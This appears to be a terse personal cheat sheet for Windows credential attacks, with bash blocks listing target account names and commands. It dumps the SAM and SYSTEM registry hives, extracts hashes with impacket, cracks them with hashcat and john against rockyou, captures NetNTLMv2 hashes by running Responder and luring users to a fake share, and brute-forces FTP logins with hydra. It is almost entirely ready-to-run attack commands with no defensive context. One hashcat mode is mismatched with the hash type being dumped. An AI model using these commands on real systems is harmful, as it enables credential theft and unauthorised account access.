
## Must-know account

```bash
Administrator
DefaultAccount
Guest
krbtgt
jason
martin
shiela
```

## Crack ntlm

- dump ntlm

```bash
reg save hklm\sam sam
reg save hklm\system system
```

- dump hash password

```bash
impacket-secretdump LOCAL -sam sam -system system
```

- crack hash

```bash
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
```

## Crack By John

```bash
john hash.txt --format=netntlmv2 --wordlist=/usr/share/wordlists/rockyou.txt
```

## Responder get ntlm

- Start listening

```bash
sudo responder -I eth0
```

- Deceiving users into online neighborhoods

```bash
\\notexist
```

- The results are stored here.

```bash
cd /usr/share/responder/logs
```

- crack the password

```bash
john /usr/share/responder/logs/hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

## Hydra Crack FTP

```bash
hydra -L user.txt -P /usr/share/wordlists/nmap.lst ftp://10.10.10.10
```